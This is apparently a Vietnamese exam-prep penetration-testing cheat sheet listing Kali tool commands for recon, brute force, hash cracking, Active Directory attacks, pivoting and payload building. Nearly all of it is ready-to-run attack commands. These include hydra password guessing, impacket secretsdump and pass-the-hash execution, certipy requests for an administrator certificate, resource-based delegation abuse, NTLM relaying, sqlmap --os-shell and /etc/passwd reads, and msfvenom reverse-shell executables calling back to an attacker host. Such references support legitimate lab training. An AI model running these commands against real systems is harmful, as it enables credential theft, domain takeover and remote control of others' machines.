# 15. TOOLS REFERENCE - CÔNG CỤ & CÂU LỆNH

> Tất cả tool đã có trên Kali. `source /home/kali/OnThi_2026/env.sh` để dùng `sshpass`, `sshuttle`, `adb`, `ligolo-proxy`, `chisel`.

## 1. Recon / Scan

### nmap

```bash
# Host discovery
nmap -sn 192.168.88.0/24 -oG hosts.txt
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp <IP>
nmap -Pn -n -p <ports> -sCV -O --version-all --script default,vuln -oA services <IP>
nmap -Pn -sU --top-ports 100 -sV -oA udp <IP>
nmap -Pn -p 445 --script smb-vuln-ms17-010,smb-enum-shares <IP>
nmap -Pn -p 80 --script http-enum,http-title,http-headers <IP>
nmap -Pn -p 22 --script ssh-auth-methods <IP>
nmap -Pn -p 3389 --script rdp-ntlm-info <IP>
```

- `-oA` lưu 3 định dạng; `-oN` text; `-oX` XML.
- `--min-rate` tăng tốc; `-T4`; tránh `-T5` với mạng yếu.
- `-sT` khi qua proxychains; `-sS` cần root.

### whatweb / curl / nikto

```bash
whatweb -a 3 http://<IP>
whatweb -a 3 https://<IP> --no-errors
curl -skI http://<IP>
curl -sk http://<IP> | head -100
curl -sk http://<IP>/robots.txt
nikto -h http://<IP> -C all -o nikto.txt
```

### gobuster / ffuf / feroxbuster / dirb

```bash
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt \
  -x php,html,txt,bak,old,zip,js,json,xml,config -t 30 -o gobuster.txt

ffuf -u http://<IP>/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt \
  -fc 404 -t 30 -o ffuf.json

feroxbuster -u http://<IP> -w /home/kali/OnThi_2026/wordlists/seclists/raft-medium-directories.txt \
  -x php,txt,bak,zip,js,json -o ferox.txt

dirb http://<IP> /usr/share/dirb/wordlists/common.txt
```

Wordlist có sẵn:
- `/usr/share/dirb/wordlists/common.txt`, `big.txt`
- `/usr/share/dirbuster/wordlists/directory-list-2.3-small.txt`, `medium`
- `/home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt`, `raft-medium-directories.txt`, `quickhits.txt`

### wpscan / joomscan / droopescan / nuclei / searchsploit

```bash
wpscan --url http://<IP>/blog/ -e ap,p,cb,dbe,bf,u --plugins-detection mixed -o wpscan.txt
joomscan -u http://<IP>
droopescan scan drupal -u http://<IP>
nuclei -u http://<IP> -tags cve -severity critical,high
nuclei -u http://<IP> -t /path/to/template.yaml
searchsploit <product> <version>
searchsploit -m <EDB-ID>        # copy exploit về thư mục hiện tại
```

### sqlmap

```bash
sqlmap -u "http://<IP>/path?id=1" --batch --dbs
sqlmap -r request.txt --batch --dbs
sqlmap -r request.txt --batch --dump -D <db> -T <table>
sqlmap -r request.txt --os-shell
sqlmap -r request.txt --file-read=/etc/passwd
sqlmap -u "http://<IP>/path?param=1*" --level=5 --risk=3
```

## 2. Brute force / Hash

### hydra

```bash
hydra -l <USER> -P /home/kali/OnThi_2026/wordlists/top1k.txt ssh://<IP> -t 4 -f -V
hydra -L users.txt -p 'Password123' ssh://<IP> -t 4 -f -V
hydra -l admin -P pass.txt http://<IP>/login.php -s 80 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid" -t 10 -f -V
hydra -l <USER> -P pass.txt ftp://<IP> -t 4 -f -V
hydra -l root -P pass.txt mysql://<IP> -t 4 -f -V
hydra -l sa -P pass.txt mssql://<IP> -t 4 -f -V
hydra -l administrator -P pass.txt rdp://<IP> -t 4 -f -V
hydra -C creds.txt ssh://<IP> -t 4 -f -V
```

### nxc (NetExec)

```bash
nxc smb <IP>
nxc smb <IP> -u <USER> -p <PASS>
nxc smb <IP> -u <USER> -p <PASS> --local-auth
nxc smb <IP> -u users.txt -p 'Password123' --continue-on-success
nxc smb <IP> -u <USER> -p <PASS> --shares --users --groups --pass-pol
nxc smb <IP> -u <USER> -p <PASS> -x whoami
nxc smb <IP> -u <USER> -H <NTHASH> -x whoami
nxc winrm <IP> -u <USER> -p <PASS>
nxc rdp <IP> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc ldap <DC> -u <USER> -p <PASS> -M laps
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound -c All --dns-server <DC>
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
nxc ftp <IP> -u <USER> -p <PASS>
nxc ssh <IP> -u <USER> -p <PASS>
nxc mysql <IP> -u root -p ''
nxc mssql <IP> -u sa -p ''
nxc nfs <IP> --shares
```

### hashcat / john

```bash
hashcat -m 1000 ntlm.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 5600 netntlmv2.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /home/kali/OnThi_2026/wordlists/rockyou.txt

john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt hashes.txt
zip2john file.zip > zip.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt zip.hash
keepass2john db.kdbx > kp.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt kp.hash
pdf2john file.pdf > pdf.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt pdf.hash
ssh2john id_rsa > ssh.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt ssh.hash
```

- `hashid <hash>` / `john --list=formats`.
- Online: crackstation.net, hashes.com.

## 3. Windows / AD

### impacket

```bash
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat -outputfile asrep.txt
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile kerb.txt
impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC> -just-dc
impacket-secretsdump -sam sam -system system LOCAL
impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>
impacket-psexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-wmiexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-smbexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-ntlmrelayx -t http://<CA>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
impacket-addcomputer <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -computer-name 'EVIL$' -computer-pass 'Pass123!'
impacket-rbcd -delegate-from 'EVIL$' -delegate-to '<TARGET>$' -action write -dc-ip <DC> <DOMAIN>/<USER>:<PASS>
impacket-getST -spn cifs/<TARGET>.<DOMAIN> -impersonate administrator -dc-ip <DC> <DOMAIN>/'EVIL$':'Pass123!'
impacket-getTGT <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-findDelegation <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-Get-GPPPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-GetLAPSPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-dacledit -action write -rights FullControl -principal <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-owneredit -action write -new-owner <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-changepasswd <DOMAIN>/<VICTIM>:<NEWPASS>@<DC> -newpass <NEWPASS>
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<IP> -windows-auth
impacket-smbserver share /home/kali/OnThi_2026/tools -smb2support
```

### certipy-ad

```bash
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -enabled -stdout
certipy-ad req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <TEMPLATE> -upn administrator@<DOMAIN> -dc-ip <DC>
certipy-ad auth -pfx administrator.pfx -dc-ip <DC>
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
```

### bloodhound-python / ldapsearch / rpcclient / smbclient / enum4linux

```bash
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
ldapsearch -x -H ldap://<DC> -D "user@domain" -w 'pass' -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName memberOf
rpcclient -U '' -N <IP> -c 'enumdomusers; enumdomgroups; querydominfo'
rpcclient -U 'user%pass' <IP> -c 'enumdomusers; enumdomgroups; querydispinfo'
smbclient -L //<IP> -N
smbclient //<IP>/share -N -c 'recurse ON; prompt OFF; mget *'
smbmap -H <IP> -R
enum4linux -a <IP>
```

### Windows remote

```bash
evil-winrm -i <IP> -u <USER> -p <PASS>
evil-winrm -i <IP> -u <USER> -H <NTHASH>
xfreerdp3 /v:<IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
xfreerdp3 /v:<IP> /u:<USER> /p:<PASS> /drive:kali,/home/kali/OnThi_2026
vncviewer <IP>::5900
```

## 4. Tunnel / Pivot

### Ligolo-ng

```bash
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# agent
./agent-linux -connect <KALI>:11601 -ignore-cert -retry &
# ligolo console
session
1
ifconfig
start
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
# Kali route
sudo ip route add 10.10.10.0/24 dev ligolo
```

### Chisel

```bash
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
chisel client <KALI>:8000 R:4445:<TARGET>:445
```

### SSH / sshpass / sshuttle

```bash
source /home/kali/OnThi_2026/env.sh
ssh -L 127.0.0.1:445:<TARGET>:445 user@<PIVOT> -N -f
ssh -R 4444:127.0.0.1:4444 user@<PIVOT> -N -f
ssh -D 1080 -N -f user@<PIVOT>
ssh -J user1@<PIVOT1> -D 1080 -N -f user2@<PIVOT2>
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>
sshpass -p 'pass' ssh -o StrictHostKeyChecking=no user@<PIVOT>
sudo sshuttle -r user@<PIVOT> 10.10.10.0/24
```

### socat / netsh

```bash
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &
socat TCP-LISTEN:445,fork TCP:<TARGET>:445 &
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=<KALI> connectport=4444
netsh interface portproxy show all
```

### proxychains

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF
proxychains4 -q nmap -sT -Pn -p- <IP>
proxychains4 -q nxc smb <IP> -u user -p pass
proxychains4 -q evil-winrm -i <IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<IP> /u:user /p:pass /cert:ignore
```

## 5. Payload / Build

### msfvenom / msfconsole

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o evil.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o evil
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
msfconsole -q
msf > use exploit/multi/handler
msf > set payload windows/x64/shell_reverse_tcp
msf > set LHOST <LHOST>
msf > set LPORT <LPORT>
msf > run
```

### gcc / mingw

```bash
gcc -O0 -Wall -o exp exp.c -lutil
gcc -static -o exp exp.c
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
x86_64-w64-mingw32-gcc -o evil.exe evil.c -lws2_32
x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"
```

## 6. Khác

### exiftool / binwalk / strings / 7z / unzip

```bash
exiftool file.pdf
exiftool file.jpg
binwalk file.bin
strings -n 8 file | head -100
7z x file.7z
unzip file.zip
unzip -l file.zip
```

### adb / kdbx / faketime / steghide

```bash
adb devices
adb connect <IP>:5555
adb shell
```

```bash
python3 /home/kali/OnThi_2026/tools/bin/kdbx_dump.py db.kdbx '<password>'
```

```bash
# Kerberos time skew: chạy tool với giờ lệch
faketime '+1 hour' nxc smb <DC> -u user -p pass
faketime '-10 minutes' certipy-ad find -u user@domain -p pass -dc-ip <DC>
```

```bash
steghide extract -sf image.jpg
steghide info image.jpg
```

### Check nhanh

```bash
/home/kali/OnThi_2026/check_env.sh
```

## 7. Lệnh kiểm tra nhanh tất cả tool

```bash
source /home/kali/OnThi_2026/env.sh
for t in nmap nxc impacket-ntlmrelayx impacket-secretsdump impacket-psexec certipy-ad bloodhound-python evil-winrm proxychains4 socat hydra gobuster ffuf feroxbuster wpscan sqlmap smbclient rpcclient ldapsearch msfvenom msfconsole gcc x86_64-w64-mingw32-gcc searchsploit john hashcat sshpass sshuttle adb; do
  command -v $t >/dev/null 2>&1 && echo "OK $t" || echo "MISS $t"
done
```

## 8. Lưu ý

- `nmap` qua proxychains: `-sT -Pn`, không `-sS`, không UDP.
- `nxc` qua tunnel: dùng `proxychains4 -q nxc ...` hoặc route Ligolo.
- `certipy`/`impacket` qua tunnel: luôn `-dc-ip <DC>` và `--dns-server`/`-ns` nếu cần.
- `sshpass` chỉ dùng khi không có key; cẩn thận lộ mật khẩu trong lịch sử shell.
- `msfvenom`/DLL: kiểm tra kiến trúc (`file evil.dll` -> PE32+ x86-64).
